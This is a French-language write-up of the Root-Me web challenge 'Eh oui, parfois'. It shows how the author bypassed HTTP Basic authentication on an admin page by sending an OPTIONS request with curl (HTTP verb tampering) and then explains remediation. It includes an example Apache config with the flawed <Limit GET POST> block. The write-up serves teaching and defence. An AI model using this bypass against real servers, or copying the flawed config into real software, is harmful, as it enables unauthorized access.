# Root-Me — Eh oui, parfois

*Ne cherchez pas trop compliqué*

> **Plateforme :** [Root-Me — Eh oui, parfois](https://www.root-me.org/fr/Challenges/Realiste/Eh-oui-parfois)  
> **Catégorie :** Réaliste  
> **Auteur :** na5sim  
> **Énoncé :** « Rendez vous dans la section d’administration. »  
> **Environnement :** [Challenge Root-Me](http://challenge01.root-me.org/realiste/ch3/)  
> **Technique :** HTTP Verb Tampering / contournement d'un contrôle d'accès dépendant de la méthode HTTP

## Objectif

Accéder à la section d'administration d'une application WebGallery 1.0, dans le cadre du challenge. Je documente ma démarche sans publier le mot de passe de validation.

## 1. Reconnaissance

J'ouvre l'application et examine son HTML :

```bash
curl -s http://challenge01.root-me.org/realiste/ch3/
```

La page présente **WebGallery 1.0**, une ancienne application de galerie photo, ainsi qu'un lien vers `format.css`. Le texte évoque un piratage passé et la suppression de fichiers. L'inspection du CSS n'apporte pas de piste décisive.

L'exploration du répertoire des images révèle un **directory listing** et un fichier `Thumbs.db`.

## 2. Piste secondaire : Thumbs.db

Je récupère le fichier, puis j'examine les chaînes Unicode :

```bash
strings -el Thumbs.db
```

Le catalogue référence notamment `test_01.png` à `test_12.png`, ainsi que les images de l'interface.

Je récupère ensuite les miniatures :

```bash
mkdir -p extracted
vinetto -o extracted Thumbs.db
```

Vinetto extrait **22 miniatures**, mais leur analyse visuelle ne fournit pas d'indice utile pour atteindre l'administration. C'est une bonne illustration d'une piste techniquement intéressante mais non nécessaire à la résolution.

## 3. Identification de la protection

Le répertoire `/admin/` existe, mais un accès classique via GET est refusé :

```bash
curl -i http://challenge01.root-me.org/realiste/ch3/admin/
```

Réponse observée :

```http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="My Realm"
```

Ce comportement montre qu'une authentification HTTP Basic est exigée pour cette requête.

## 4. Tester une autre méthode HTTP

Je vérifie ensuite comment la ressource réagit à la méthode `OPTIONS` :

```bash
curl -i -X OPTIONS http://challenge01.root-me.org/realiste/ch3/admin/
```

**Résultat observé :**

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
```

Contrairement au GET, cette requête reçoit directement le contenu HTML d'une page intitulée **Admin section**, qui contient le mot de passe de validation. La valeur de ce mot de passe est volontairement masquée ici.

## 5. Comprendre la vulnérabilité

Il s'agit d'un cas de **HTTP Verb Tampering** : une méthode HTTP obtient un contenu protégé alors qu'une autre est soumise à une authentification.

Une configuration Apache ancienne ou incorrecte pourrait, par exemple, limiter l'obligation d'authentification à certaines méthodes :

```apache
<Limit GET POST>
    AuthType Basic
    AuthName "My Realm"
    AuthUserFile /chemin/vers/.htpasswd
    Require valid-user
</Limit>
```

Cet extrait est **un exemple pédagogique**, pas la configuration réelle du serveur, qui n'a pas été consultée. Le comportement observé démontre une différence de contrôle selon la méthode HTTP, sans prouver son implémentation exacte.

### Pourquoi c'est problématique

Une ressource sensible ne doit pas devenir accessible simplement parce que le client utilise une autre méthode HTTP. Un code `401` sur GET ne garantit donc pas, à lui seul, que tous les accès sont protégés.

## 6. Remédiation

Sur un serveur Apache utilisant Basic Auth, appliquer les exigences d'authentification au répertoire protégé sans les enfermer dans une directive `<Limit GET POST>` :

```apache
AuthType Basic
AuthName "Administration"
AuthUserFile /chemin/hors-web/.htpasswd
Require valid-user
```

Vérifier ensuite le comportement avec les méthodes HTTP prises en charge, et désactiver celles qui ne sont pas nécessaires. Le contrôle doit être cohérent au niveau de l'application et du serveur.

## 7. Leçons retenues

- Face à un `401 Unauthorized`, examiner le mécanisme de protection.
- Tester les méthodes HTTP autorisées dans le périmètre du lab.
- Ne pas confondre `OPTIONS` avec une méthode forcément inoffensive : son traitement dépend du serveur.
- Savoir abandonner une piste secondaire : `Thumbs.db` n'était pas requis pour réussir ici.
- **Ne pas chercher trop compliqué** : une requête `curl` ciblée a suffi.

## Classification

| Élément | Valeur |
|---|---|
| Domaine | Web / contrôle d'accès |
| Vulnérabilité | HTTP Verb Tampering |
| Conséquence | Contournement d'authentification |
| Outil principal | curl |
| Référence indicative | CWE-288 — Authentication Bypass Using an Alternate Path or Channel |

---

[Retour à l'index des writeups](../../README.md)
